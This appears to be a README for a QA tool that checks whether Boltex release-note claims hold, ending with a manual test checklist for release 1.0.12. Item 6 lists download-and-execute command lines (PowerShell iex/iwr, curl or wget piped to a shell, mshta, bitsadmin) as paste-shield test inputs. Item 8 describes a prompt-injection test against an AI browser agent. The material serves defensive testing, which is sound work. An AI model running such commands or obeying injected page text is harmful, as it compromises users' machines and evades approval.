# Release-notes claim tracker

Every Boltex release note makes promises: "lower idle RAM", "update in place, all data
carries over", "blocks outbound traffic before DNS resolution". This folder turns each
promise into a tracked item with a status per release, so the gate can say which claims
were checked, which held, which did not, and which still need a person.

Three steps: **extract** (rules, no model), **curate** (a human writes the oracle), and
**evaluate** (read every suite's results and decide).

```
releases/<v>/NOTES.md --extract--> claims/auto/<v>.json --+
claims/registry.yaml (hand-curated oracles) ---------------+--evaluate--> results/<v>/claims.json
results/<v>/*.json + results/<previous>/*.json ------------+
claims/static_checks.py (published artifacts) -------------+
```

## Commands

```sh
uv run python -m claims.extract --sync                  # claims/auto/<v>.json for every recorded release
uv run python -m claims.extract --version 1.0.12        # print one release's claims
uv run python -m claims.evaluate --version 1.0.12       # write results/1.0.12/claims.json
uv run python -m claims.evaluate --all --summary-md     # every curated release plus the latest, and a table
uv run python -m claims.evaluate --version 1.0.12 --no-static   # no artifact downloads
uv run python -m claims.evaluate --manual-md 1.0.12     # the manual checklist for a release
uv run python -m claims.record --version 1.0.12 --slug <slug> --status pass --note "..."   # log a manual result
uv run pytest -q tests/claims
```

Run suites from the main checkout with `BOLTEX_PRIVATE=$PWD/private` so a sensitive claim
result lands in the main checkout's private folder.

## 1. Extraction (`extract.py`)

Deterministic and rule-based, so it runs in CI and gives the same output for the same notes.

- A claim candidate is every bullet under a `##` or `###` heading, every nested bullet (a
  child of the bullet above it), and the rare plain paragraph under a heading.
- The slug comes from the bold lead-in (`**Lower idle CPU.**` gives `lower-idle-cpu`). A
  bullet without a lead-in uses its first seven words, with versions and inline code
  dropped. Slugs are at most 60 characters and end on a whole word.
- `Upgrading` bullets get fixed slugs (`upgrade-in-place`, `bundled-extension-version`) so
  the same promise has the same check id in every release.
- The intro paragraph is kept as `summary`, not as claims. Acknowledgement sections are
  skipped. "Coming next" bullets are kept with `is_claim: false`.
- Each claim records release, section, subsection, lead-in, the exact bullet text
  (`quote`), its sentences, the line number, and parent and children.

`claims/auto/<v>.json` adds `curated`, `needs_curation` and the list of uncurated slugs,
by comparing with the registry. The watcher workflow runs `--sync` right after
`gate watch`, so a new release (1.0.13 onward) gets its extracted list and a
`needs_curation: true` flag in the same commit that records it. Until someone curates it,
the evaluator reports every claim of that release as `skip` with "needs curation" and the
coverage check `claims.<v>.meta.coverage` as `warn`.

Claims per release, from `claims/auto/` (sub-bullets counted separately):

| release | 1.0.0 | 1.0.1 | 1.0.2 | 1.0.3 | 1.0.4 | 1.0.5 | 1.0.6 | 1.0.7 | 1.0.8 | 1.0.9 | 1.0.10 | 1.0.11 | 1.0.12 |
|---|---|---|---|---|---|---|---|---|---|---|---|---|---|
| claims | 29 | 8 | 12 | 9 | 14 | 11 | 40 | 36 | 31 | 20 | 24 | 32 (22 + 10 sub) | 23 (20 + 3 sub) |

## 2. Curation (`registry.yaml`)

One hand-written entry per claim of 1.0.10, 1.0.11 and 1.0.12 (79 entries): a short exact
quote, a category, the checks that can test it, an oracle that says what pass means in
numbers, the rationale for any threshold, manual steps for a person where automation
cannot reach, and a not-testable reason where black-box testing cannot reach. The format
is documented at the top of the file. `tests/claims/test_registry.py` fails if a curated
release has a claim without an entry or a quote that is not an exact substring of the notes.

Thresholds, and why:

- **Idle RAM** (`matrix.idle.ram`, `idle_rss_mb_mean`): at least 5% below the previous
  release on each platform. "Dramatically" would mean much more; 5% is the floor below which
  a difference between two single runs on shared CI runners is not convincing. It should be
  replaced by the measured run-to-run spread once the matrix suite repeats runs.
- **Idle CPU** (`matrix.idle.cpu`, `idle_cpu_pct_mean`): at least 10% relative. Idle CPU is
  a small number, so its relative noise is larger than for RSS.
- **Sizes**: exact bytes from the release record, so no noise. 5% for "smaller macOS
  downloads"; 1% for the Apple Silicon payload, because the x86_64 updater bundle, which the
  notes do not claim changed, moved +0.28% between 1.0.9 and 1.0.10.
- **Extension New Tab**: offline, over the extension suite's 5 cold new tabs (`NEWTAB_RUNS`,
  default 5), median first contentful paint at most 200 ms and the slowest at most 1,000 ms
  ("eliminated multi-second stalls" read plainly). The evaluator reads the extension checks'
  statuses, not these numbers, so the claim is partly, not failed. The unpaired 1.0.12 results
  have offline FCP medians of 1896 ms (Chrome) and 1574 ms (Firefox), above this line; a
  paired run has not been done.

## 3. Evaluation (`evaluate.py`)

Each `testable_by` item is one of: a result check id or glob (`masking.airgap.*`) looked up
in every `results/<v>/*.json` except `claims.json` (the private copy of a file wins when it
exists, so a sensitive failure is seen as a failure); a comparative item that reads a metric
from this release and the previous one; or `static.<name>`, a check in `static_checks.py`.

How a claim gets its status:

| claim status | when | result status | notes |
|---|---|---|---|
| verified | every automated item passed and nothing is left (or a person recorded pass for the rest) | pass | |
| failed | any item failed, or a person recorded fail | fail | which item failed |
| partly | some items passed or warned, others are open; or all passed but the claim is only partly coverable | warn | open items |
| untested-yet | checks exist but none has a result yet | skip | "check not run yet: <ids>" |
| manual | only a person can check it, and nobody has recorded a result | manual | the pass criterion; steps in the registry |
| not-testable | nothing black-box can check it | skip | "not testable black-box: <reason>" |

Comparative oracles compare the same check on the same platform in both releases, and only
when both runs come from the same runner type (OS, architecture, CI or local, and OS release
major.minor, plus the runner image when a suite records one). Different runner types give
"refusing to compare" and the claim stays untested-yet. A missing baseline is also
untested-yet, never a pass. A reduction smaller than the floor is partly; no reduction is a
failure.

A claim check is marked sensitive when any check it relies on is sensitive, so it is left out
of the public `claims.json` entirely. A lead-in bullet with sub-bullets (`rollup`) takes
its status from its children plus its own items.

Manual results: a person runs the steps and records the outcome with `claims.record`, which
writes `results/<v>/exploratory.json` (`exploratory.claims.<slug>`). The next evaluation uses it.

## 4. Static checks on published artifacts (`static_checks.py`)

These run now, without installing anything. Inputs are release.json, small JSON assets, the
extension `manifest.json` and zip directory (names, sizes, CRCs; no JavaScript is read),
Sparcle's published allowlist manifest, and each macOS .dmg's UDIF trailer and XML header,
read with two HTTP Range requests (the metadata `hdiutil imageinfo` prints; about 30 KB per
image instead of 100 MB). Results are cached under `~/Work/boltex-cache/<v>/claims-static/`.
Total downloaded for this work: about 14 MB (extension packages, allowlist zips, small JSON
and signature files for 1.0.9 to 1.0.12) plus about 300 KB of DMG headers.

| check | what it reads | 1.0.10 | 1.0.11 | 1.0.12 |
|---|---|---|---|---|
| `installer-size-delta` | asset sizes vs previous release | macOS .dmg -24.96% (arm64), -17.27% (x86_64); arm64 .pkg and updater bundle -4.77% | all 10 installers and bundles grew 0.99% to 1.77% | all grew 0.16% to 0.41% |
| `dmg-compression` | UDIF block types | both .dmg 100% LZMA (ULMO); 1.0.9 was zlib (UDZO) | | |
| `extension-version-bump` | `extension_versions` | none (1.0.89 both) | 1.0.89 to 1.0.91 | 1.0.91 to 1.0.95 |
| `extension-compat` | bolt-extension-compat.json | pass | pass | pass |
| `extension-duplicate-content-scripts` | content_scripts entries | 1 identical duplicate entry (Chrome and Firefox) | 0 identical; 8 files still listed in several overlapping entries | same as 1.0.11 |
| `extension-permissions-narrowed` (Firefox) | permissions, host_permissions | unchanged | `nativeMessaging` and 4 host permissions removed | unchanged |
| `firefox-update-channel` | bolt-firefox-updates.json, bolt-firefox.xpi | pass | **fail**: the published update manifest tops out at 1.0.89, and bolt-firefox.xpi is byte-identical to bolt-firefox-1.0.89.xpi, so the channel did not offer 1.0.91 | pass (offers 1.0.95, hash matches) |
| `extension-newtab-packaged` | chrome_url_overrides, CSP, file list | pass | pass | pass; newtab.html 4,088 to 11,330 bytes, newtab.js 9,416 to 26,148 bytes |
| `safari-appex-signed-universal` | Sparcle's allowlist manifest | pass | pass (appex hash changed vs 1.0.10) | pass |
| `updater-manifests-current` | latest-enterprise-*.json and .sig | 4 of 4 | 4 of 4 | 4 of 4 |

Only the checks a claim names are attached to that claim; the table shows every check on
every release for context. Not covered by any claim: the 1.0.10 intro says it "trims
installer download size", but only the macOS bullet is a tracked claim, and the Windows and
Linux installers grew 0.14% to 1.49% in that release, as did the macOS x86_64 .pkg (+0.27%).

## 5. Coverage (evaluated on 2026-12-27 against the committed results)

Output of `uv run python -m claims.evaluate --all --summary-md` (79 claims in all):

| release | claims | verified | partly | failed | untested-yet | manual | not testable | with automated check | manual only | not testable only |
|---|---|---|---|---|---|---|---|---|---|---|
| 1.0.10 | 24 | 1 | 1 | 0 | 7 | 13 | 2 | 9 | 13 | 2 |
| 1.0.11 | 32 | 0 | 4 | 1 | 1 | 24 | 2 | 6 | 24 | 2 |
| 1.0.12 | 23 | 0 | 4 | 0 | 4 | 15 | 0 | 8 | 15 | 0 |

"With automated check" counts claims that name at least one check (result, comparative or
static). Many of them also have a manual or not-testable part; the registry says which. The
install matrix has run for 1.0.12 only and the macOS signing checks for 1.0.11 and 1.0.12
only, so claims of earlier releases that need those results, and comparative claims that need
a matrix baseline from the previous release, stay untested-yet. The other untested-yet
claims name a check no suite produces yet (listed below) or one that needs the paired masking
run. Re-running `claims.evaluate` after new results land moves those claims without any change
here.

What the statuses above rest on today:

- **verified (1)**: 1.0.10 smaller macOS downloads (the three static checks above).
- **failed (1)**: 1.0.11 browser extension hardening, because Firefox users of the
  self-hosted channel were not offered the shipped 1.0.91 package (fixed in 1.0.12). This is
  a judgement on the release's published update manifest and download link; the live
  `sparcle.app/releases/latest/` copy was not queried.
- **partly (9)**: upgrade in place for each release (updater manifests and signatures line up;
  `matrix.upgrade.data-survives` has results for 1.0.12 only, where one of six formats warned,
  and real content survival is manual); 1.0.11 Firefox and Vivaldi open tabs
  (`extension.load.firefox` is warn); 1.0.11 duplicate content-script injection (identical
  entry removed, overlapping listings remain; only a runtime count can say whether scripts run
  twice); 1.0.11 Safari extension (vendor manifest and macOS signing checks pass, manual part
  open); 1.0.12 instant New Tab (static parts pass, unpaired timing as in the threshold note
  above); 1.0.12 browser agent and packaging safeguards (automated part passes, manual part
  open); 1.0.12 fewer false-positive alerts on non-AI sites (`masking.fpr` passes in the
  unpaired run, the rest is not testable black-box).
- **untested-yet (12)**: 1.0.10 idle RAM, idle CPU, home node, packaging fixes, signed
  security pack, quieter logs, enterprise-only integrations; 1.0.11 browser automation; 1.0.12
  offline decoders, air-gap and egress ledger, concealed clipboard, Zen summon and background
  overhead.

Check ids the registry expects but no suite produces yet (proposed, following the
conventions): `masking.egress.url-lookups`, `masking.egress.idle`, `masking.egress.decoders`,
`masking.logs.secrets`, `matrix.clipboard.concealed`. Ids taken from the shared conventions:
`matrix.idle.ram`, `matrix.idle.cpu`, `matrix.upgrade.data-survives`, `matrix.daemon.*`,
`masking.airgap.*`, `masking.ledger.*`, `masking.fpr`, `extension.newtab.*`,
`extension.load.firefox`, `integrity.codesign.darwin-*`, `integrity.notarization.*`,
`integrity.extension.permissions.*`.

Not covered: releases 1.0.0 to 1.0.9 are extracted but not curated; claims in the intro
paragraph of each release; anything that needs an Enterprise tenant, a real sign-in, two
linked devices or a man-in-the-middle on Sparcle's servers (each such entry says so).

## 6. Manual checks for the latest release (1.0.12)

The exploratory pass for 1.0.12. Use only generated fake data and reserved names
(example.com, *.test, 192.0.2.0/24, 203.0.113.0/24). Record each result with
`claims.record`; anything security-relevant gets `--sensitive` and a note in
`private/claims/NOTES.md`, never in a public file. Regenerate this list with
`uv run python -m claims.evaluate --manual-md 1.0.12`.

1. **offline-security-decoders-in-the-launcher** (security; the part automation cannot reach)
   - Generate locally: a JWT with alg none and one with HS256; SAML Response XML with no Signature; a self-signed X.509 PEM that expired yesterday; an OAuth2 authorize URL without code_challenge; a CSP with 'unsafe-inline'; a CVSS 3.1 vector; the CIDR 192.0.2.0/24.
   - Paste each into the Launcher; screenshot the decoder output.
   - Pass: alg none flagged as weak, missing SAML signature flagged, expiry flagged, PKCE gap flagged, unsafe-inline flagged, CVSS scored, CIDR expanded; 7 of 7.
2. **one-click-browser-security-posture-drawer** (security; only a person can check this)
   - Run a local HTTPS server (self-signed RSA 2048, SANs posture.test and www.posture.test) that sends HSTS, a CSP, COOP, Referrer-Policy and one Set-Cookie without Secure.
   - Open it, click the lock icon; also open Library > Security Posture.
   - Compare every reported field with what the server sends; narrow the window to check the compact header bar.
   - Pass: All fields match; the missing Secure flag is reported; counts equal the listed findings; the bar folds to one row.
3. **local-brand-clone-detection-flags-lookalike** (security; only a person can check this)
   - Map storage-bucket-1234.web.app.test and login.brand.test to a local server via the hosts file.
   - Serve a simple login page with a well-known brand's name and colors (fixture made locally, no copied assets) on both.
   - Pass: Flag on the shared-hosting host; no flag on the other; no network lookup in the capture.
4. **vault-off-origin-password-reuse-warnings-catch** (security; only a person can check this)
   - Save a generated fake credential for corp.example.test in the Vault.
   - On other.example.test (local server), type the same password into a password field; do not submit.
   - Pass: Warning appears; no outbound request during typing.
5. **download-risk-badges-inspect-downloaded** (security; only a person can check this)
   - Serve locally: invoice.pdf.exe, a name with U+202E (right-to-left override) before 'fdp.exe', setup.ps1, a zip containing run.lnk; benign report.pdf and photo.png. All files are harmless text.
   - Download each in Boltex Browser and screenshot the Downloads panel.
   - Pass: 4 of 4 risky badged, 0 of 2 benign badged.
6. **clickfix-malicious-paste-shield-and-shape-aware-pasteblock** (security; only a person can check this)
   - Prepare 10 harmless lookalikes (every URL under example.com): powershell -enc <base64 of Write-Output hi>; powershell -w hidden -c iex (iwr https://example.com/a.ps1); curl -fsSL https://example.com/x.sh | sh; wget -qO- https://example.com/x | bash; mshta https://example.com/a.hta; wscript //e:jscript x.txt; cscript //nologo x.vbs; cmd /c c^u^r^l https://example.com; rundll32 url.dll,FileProtocolHandler https://example.com/a.exe; bitsadmin /transfer j https://example.com/a.exe %TEMP%\a.exe. And 5 benign ones: ls -la, git status, npm test, python3 --version, echo hello.
   - Paste each into the Launcher and into PasteBlock / the Drop Sheet.
   - Drop a generated test.key, test.p12 and test.pfx, and a .env with 3 fake values.
   - Pass: Counts as stated; no key material shown; .env values masked in the preview.
7. **os-concealed-clipboard-protection** (privacy/egress; the part automation cannot reach)
   - If the automated check is not available: copy a fake secret from Boltex, then list pasteboard types (macOS: a two-line Swift or pyobjc script printing NSPasteboard.general.types) or clipboard formats (Windows: PowerShell Get-Clipboard -Format is not enough; use a small script calling EnumClipboardFormats).
   - Wait for the TTL and check the clipboard again.
   - Pass: Flags present on both OSes; clipboard cleared after TTL; Win+V history does not show the item.
8. **stricter-browser-agent-and-packaging-safeguards** (security; the part automation cannot reach)
   - Needs an AI browser automation session: point it at a local page with untrusted text that asks it to click a form's Submit; it must stop and ask for approval first.
   - Private, disposable macOS VM only: copy the installed app, change one byte in a resource inside the Safari extension appex, launch the copy, try to enable the extension. Record the result in private/claims/NOTES.md only.
   - Pass: Approval prompt appears before the state-changing action; the tampered extension is refused.
9. **unified-boltex-apps-gallery-with-one-click-signed-pack** (other; only a person can check this)
   - Open Settings > Boltex Apps; count rows in Boltex packs; screenshot the status column.
   - Install the Stripe catalog pack; type =stripe in the Launcher.
   - Pass: 3 tabs; 20 rows with status; both =stripe-billing and the built-in chip present.
10. **safer-whisper-open-in-boltex-handoff** (UI/visual; only a person can check this)
   - Copy a plain sentence, an error trace, minified JSON and a fake secret, one at a time; press Open in Boltex on each Whisper suggestion.
   - Copy text A, change the clipboard to B before pressing Open in Boltex on A's suggestion.
   - Pass: Exact text each time; trace and JSON open on /ai; the secret goes to PasteBlock; the changed-clipboard case shows feedback, not a card subtitle.
11. **universal-bulk-select-across-files-clips-notes-and-chats** (accessibility; only a person can check this)
   - In /files, /clips, /notes and /chats: type text in the search box and press Cmd/Ctrl+A (must select the text, not rows); clear it and press again (must select rows).
   - Arrow to a row, press Space, then Esc.
   - Pass: 4 of 4 lists behave as stated.
12. **files-rename-button-and-drag-out-onto-boltex** (UI/visual; only a person can check this)
   - Open /files on a folder of 3 generated text files; rename one through the footer button.
   - Select 2 and drag them onto the Boltex window; also drag a 0-byte file and an unreadable file.
   - Pass: Rename works; Drop flow opens with both files; clear errors for the edge cases.
13. **instant-offline-ready-extension-new-tab** (extension; the part automation cannot reach)
   - Signed in to the extension (test account): open a New Tab, sign out, open a New Tab.
   - Pass: After sign-out the cached backdrop snapshot is gone on the very next New Tab.
14. **shared-calm-and-zen-studio-in-the-extension-new-tab** (extension; only a person can check this)
   - In Chrome with the extension: open a New Tab, open Customize Studio, pick a landscape, set the scrim slider, upload a local photo.
   - Open a New Tab in the built-in Boltex Browser: its backdrop must be unchanged.
   - Turn on Privacy Mode; check that names, emails and recent items on the New Tab are redacted.
   - Pass: All three hold.
15. **full-width-responsive-send-to-switcher-rail** (UI/visual; only a person can check this)
   - Enable 3 AI assistants and 2 connectors. Screenshot the Send to rail at 1920, 1280 and 800 px.
   - Pass: No ellipsis at 1920 and 1280 px; smooth horizontal scroll at 800 px; rail quiet at rest.
16. **quick-google-search-and-zero-jitter-launcher-stability** (UI/visual; only a person can check this)
   - Type a plain query and press Cmd/Ctrl+G.
   - Type a query containing a generated fake API key and press Cmd/Ctrl+G.
   - Record the Launcher at 60 fps while typing a 12-character query that keeps 5 rows matching; check row order frame by frame.
   - Paste emoji-heavy text at the PasteBlock length limit; check truncation counts bytes, not characters.
   - Pass: Search opens; DLP prompt for the secret; no row jumps; truncation at the stated byte limit.
17. **compact-resizable-browser-library-panel-and-smart-responsive** (UI/visual; only a person can check this)
   - Open Library > Bookmarks; drag the panel edge; scroll the right pane; check import and export buttons are fully visible.
   - Narrow the window in 100 px steps and screenshot tab actions.
   - Measure the Welcome Not now contrast ratio.
   - Pass: All hold; contrast at least 4.5:1.
18. **flicker-free-macos-zen-summon-and-lower-background-overhead** (UI/visual; the part automation cannot reach)
   - macOS at 60 Hz: record the screen at 60 fps (ffmpeg -f avfoundation -framerate 60).
   - Summon Zen 10 times with the shortcut, 3 seconds apart.
   - Extract the frames around each summon and count frames where a grey strip shows at the window side, and frames where the window passes its final edge.
   - Pass: 0 rim frames and 0 overshoot frames in 10 summons.
19. **conflict-free-zero-mouse-keyboard-reachability** (accessibility; only a person can check this)
   - Disconnect the mouse and trackpad (or ignore them). Walk Launcher, Settings search, Browser Library and tab actions, a Toast (Alt+Shift+N), a Banner, a Dialog, a Menu and an SFTP transfer with Tab, Shift+Tab, arrows, Enter, Space and Escape.
   - For each surface record: controls reached / controls visible, focus ring visible (yes/no), focus restored on Escape (yes/no).
   - Pass: Every surface 100% reachable, focus always visible, focus restored on every Escape.
20. **upgrade-in-place** (upgrade; the part automation cannot reach)
   - A person signs a test account in on 1.0.11, updates, and checks it is still connected.
   - Pass: The account is still connected after the update.
